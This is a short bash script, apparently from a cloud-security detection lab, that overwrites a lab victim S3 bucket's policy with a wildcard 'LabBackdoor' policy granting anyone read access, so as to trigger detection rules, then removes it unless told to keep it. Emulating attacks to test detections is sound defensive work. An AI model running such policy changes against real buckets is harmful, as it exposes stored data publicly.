#!/usr/bin/env bash
# Attack 15: replace the victim bucket policy with a world-readable wildcard policy -> DET-14/DET-15.
set -euo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
bash "$ROOT/scripts/safety_check.sh"

: "${LAB_VICTIM_BUCKET:?set LAB_VICTIM_BUCKET to the terraform output victim_bucket}"
POLICY="$(mktemp)"
trap 'rm -f "$POLICY"' EXIT
cat >"$POLICY" <<JSON
{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "LabBackdoor",
    "Effect": "Allow",
    "Principal": "*",
    "Action": "s3:GetObject",
    "Resource": "arn:aws:s3:::${LAB_VICTIM_BUCKET}/*"
  }]
}
JSON
aws s3api put-bucket-policy --bucket "$LAB_VICTIM_BUCKET" --policy "file://$POLICY"
echo "Wildcard Principal policy written to $LAB_VICTIM_BUCKET -> DET-15 (PutBucketPolicy)."

if [ "${KEEP:-0}" != "1" ]; then
  aws s3api delete-bucket-policy --bucket "$LAB_VICTIM_BUCKET"
  echo "Cleanup: deleted bucket policy from $LAB_VICTIM_BUCKET"
fi
